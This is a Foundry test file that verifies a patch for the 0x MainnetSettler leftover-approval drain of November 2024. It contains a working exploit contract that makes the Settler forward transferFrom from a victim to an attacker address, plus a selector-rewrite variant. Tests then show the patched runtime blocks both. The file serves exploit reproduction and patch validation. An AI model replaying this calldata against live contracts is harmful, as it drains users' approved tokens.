// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the 0x MainnetSettler (Nov 2024) leftover-approval drain.
//
// The fix (patch/fix.diff): basicSellToPool() reverts with ConfusedDeputy when the calldata it
// is about to send to the pool starts with the transferFrom selector. The check sits right
// before pool.call, after the amount rewrite, so it sees the bytes that are actually sent.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-11-MainnetSettler_exp --match-path test/MainnetSettler_patch.sol -vv

interface IHold {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface ISettler {
    struct AllowedSlippage {
        address recipient;
        address buyToken;
        uint256 minAmountOut;
    }

    function execute(AllowedSlippage calldata, bytes[] calldata, bytes32) external payable returns (bool);
}

address constant SETTLER = 0x70bf6634eE8Cb27D04478f184b9b8BB13E5f4710;
address constant HOLD = 0x68B36248477277865c64DFc78884Ef80577078F3;
address constant VICTIM = 0xA31d98b1aA71a99565EC2564b81f834E90B1097b;
address constant ATTACKER_EOA = 0x3A38877312D1125d2391663CBa9f7190953Bf2d9;
uint256 constant STOLEN = 308453642481581939556432141;
bytes4 constant BASIC = 0x38c9c147;
bytes32 constant ZID = hex"e0b1db9e7c871328327e3f9e0000000000000000000000000000000000000000";

/// The DeFiHackLabs attack from test/MainnetSettler_exp.sol, unchanged (same BASIC payload,
/// same ignored low-level call), under its own names so it can run against both versions.
contract SettlerDrainer {
    constructor() {
        bytes memory call1 = abi.encodeWithSelector(
            BASIC, uint256(0), uint256(10000), HOLD, uint256(0), uint256(160), uint256(100)
        );
        bytes memory call2 = abi.encodeWithSelector(bytes4(0x23b872dd), VICTIM, ATTACKER_EOA, STOLEN);
        bytes[] memory actions = new bytes[](1);
        actions[0] = abi.encodePacked(call1, call2);
        bytes memory data = abi.encodeWithSelector(
            ISettler.execute.selector, ISettler.AllowedSlippage(address(0), address(0), 0), actions, ZID
        );
        (bool ok,) = SETTLER.call(data);
        ok;
    }
}

/// A minimal "pool" for an honest BASIC sell: the pool pulls the sell token from the
/// Settler with the approval the Settler gives it, and pays ETH back to the Settler.
contract MockHoldPool {
    uint256 public constant WEI_PER_HOLD = 1e6; // 1e18 Hold -> 1e6 wei

    function sell(uint256 amount) external returns (uint256 out) {
        require(IHold(HOLD).transferFrom(msg.sender, address(this), amount), "pull failed");
        out = amount / 1e18 * WEI_PER_HOLD;
        (bool ok,) = msg.sender.call{value: out}("");
        require(ok, "pay failed");
    }

    receive() external payable {}
}

/// A token the attacker controls. With bps = 10000 and offset = 0, basicSellToPool writes
/// balanceOf(Settler) verbatim over data[0..32), so this word can turn calldata that does not
/// start with transferFrom into calldata that does. allowance() is max, so no approve is sent.
contract SpliceToken {
    uint256 public immutable word;

    constructor(uint256 w) {
        word = w;
    }

    function balanceOf(address) external view returns (uint256) {
        return word;
    }

    function allowance(address, address) external pure returns (uint256) {
        return type(uint256).max;
    }
}

contract MainnetSettlerPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x70bf6634ee8cb27d04478f184b9b8bb13e5f4710.hex";
    error ConfusedDeputy();

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 21230768 - 1);
        vm.label(SETTLER, "MainnetSettler");
        vm.label(HOLD, "Hold");
        vm.label(VICTIM, "Victim");
    }

    function _applyPatch() internal {
        vm.etch(SETTLER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    // The plain CREATE address of the PoC's deployer already holds code in the fork state
    // (the original testPoC() hits CreateCollision), so the drainer is deployed with CREATE2.
    // The deployer does not matter: the payload sends the victim's Hold to the attacker EOA.
    function _attack() internal {
        new SettlerDrainer{salt: keccak256("MainnetSettler_patch")}();
    }

    /// Control: on the original code the attack drains the victim through its approval.
    function test_vulnerable_drainsVictimApproval() public {
        assertEq(IHold(HOLD).balanceOf(VICTIM), STOLEN, "victim balance at fork block");
        assertEq(IHold(HOLD).allowance(VICTIM, SETTLER), type(uint256).max, "infinite approval");
        _attack();
        emit log_named_decimal_uint("vulnerable: attacker Hold", IHold(HOLD).balanceOf(ATTACKER_EOA), 18);
        emit log_named_decimal_uint("vulnerable: victim Hold", IHold(HOLD).balanceOf(VICTIM), 18);
        assertEq(IHold(HOLD).balanceOf(ATTACKER_EOA), STOLEN, "attacker took the victim's Hold");
        assertEq(IHold(HOLD).balanceOf(VICTIM), 0, "victim drained");
    }

    /// Patched: the same attack moves nothing; the Settler refuses to forward the transferFrom.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        _attack();
        emit log_named_decimal_uint("patched: attacker Hold", IHold(HOLD).balanceOf(ATTACKER_EOA), 18);
        emit log_named_decimal_uint("patched: victim Hold", IHold(HOLD).balanceOf(VICTIM), 18);
        assertEq(IHold(HOLD).balanceOf(ATTACKER_EOA), 0, "attacker gets nothing");
        assertEq(IHold(HOLD).balanceOf(VICTIM), STOLEN, "victim keeps every token");
        assertEq(IHold(HOLD).allowance(VICTIM, SETTLER), type(uint256).max, "allowance never used");

        // The exploit swallows the failure; called directly, execute() reverts with ConfusedDeputy.
        bytes[] memory actions = new bytes[](1);
        actions[0] = abi.encodeWithSelector(
            BASIC, address(0), uint256(10000), HOLD, uint256(0),
            abi.encodeWithSelector(IHold.transferFrom.selector, VICTIM, ATTACKER_EOA, STOLEN)
        );
        vm.prank(ATTACKER_EOA, ATTACKER_EOA);
        vm.expectRevert(ConfusedDeputy.selector);
        ISettler(SETTLER).execute(ISettler.AllowedSlippage(address(0), address(0), 0), actions, ZID);
        assertEq(IHold(HOLD).balanceOf(VICTIM), STOLEN, "victim still whole");
    }

    /// Patched: the amount rewrite cannot smuggle a transferFrom in either. The calldata the
    /// attacker passes starts with 0x00000000; the Settler's own `mstore` of the "amount" at
    /// offset 0 rewrites its first 32 bytes into transferFrom(victim, ...). The check runs on
    /// the calldata actually sent, so execute() reverts and nothing moves.
    function test_patched_rewrittenSelectorBlocked() public {
        bytes memory wanted = abi.encodeWithSelector(IHold.transferFrom.selector, VICTIM, ATTACKER_EOA, STOLEN);
        uint256 word;
        assembly {
            word := mload(add(wanted, 32))
        }
        SpliceToken splice = new SpliceToken(word);
        bytes memory sent = abi.encodePacked(bytes4(0), _slice(wanted, 4));
        assertTrue(bytes4(sent) != IHold.transferFrom.selector, "passed calldata is not a transferFrom");

        bytes[] memory actions = new bytes[](1);
        actions[0] = abi.encodeWithSelector(BASIC, address(splice), uint256(10000), HOLD, uint256(0), sent);

        _applyPatch();
        vm.prank(ATTACKER_EOA, ATTACKER_EOA);
        vm.expectRevert(ConfusedDeputy.selector);
        ISettler(SETTLER).execute(ISettler.AllowedSlippage(address(0), address(0), 0), actions, ZID);

        emit log_named_decimal_uint("patched (rewrite path): attacker Hold", IHold(HOLD).balanceOf(ATTACKER_EOA), 18);
        emit log_named_decimal_uint("patched (rewrite path): victim Hold", IHold(HOLD).balanceOf(VICTIM), 18);
        assertEq(IHold(HOLD).balanceOf(ATTACKER_EOA), 0, "attacker gets nothing");
        assertEq(IHold(HOLD).balanceOf(VICTIM), STOLEN, "victim keeps every token");
        assertEq(IHold(HOLD).allowance(VICTIM, SETTLER), type(uint256).max, "allowance never used");
    }

    function _slice(bytes memory b, uint256 from) internal pure returns (bytes memory out) {
        out = new bytes(b.length - from);
        for (uint256 i; i < out.length; ++i) {
            out[i] = b[from + i];
        }
    }

    /// Patched: an honest BASIC sell still works — the Settler approves the pool, the pool pulls
    /// the Settler's own Hold with transferFrom, pays ETH, and the slippage check forwards it.
    function test_patched_basicSellToPoolStillWorks() public {
        _applyPatch();
        MockHoldPool pool = new MockHoldPool();
        vm.deal(address(pool), 1 ether);
        address taker = makeAddr("taker");
        uint256 sellAmount = 1_000e18;
        // 1,000 Hold already sit in the Settler, as after a TRANSFER_FROM action (funded here from a holder).
        vm.prank(VICTIM);
        IHold(HOLD).transfer(SETTLER, sellAmount);

        bytes[] memory actions = new bytes[](1);
        actions[0] = abi.encodeWithSelector(
            BASIC, HOLD, uint256(10000), address(pool), uint256(4),
            abi.encodeWithSelector(MockHoldPool.sell.selector, uint256(0)) // amount spliced in by the Settler
        );
        uint256 expectedOut = 1_000 * pool.WEI_PER_HOLD();
        vm.prank(taker, taker);
        ISettler(SETTLER).execute(
            ISettler.AllowedSlippage(taker, 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE, expectedOut), actions, ZID
        );

        assertEq(IHold(HOLD).balanceOf(address(pool)), sellAmount, "pool pulled the Settler's Hold");
        assertEq(IHold(HOLD).balanceOf(SETTLER), 0, "Settler keeps nothing");
        assertEq(taker.balance, expectedOut, "taker received the ETH out");
        emit log_named_uint("patched: honest BASIC sell, ETH out (wei)", taker.balance);
    }
}
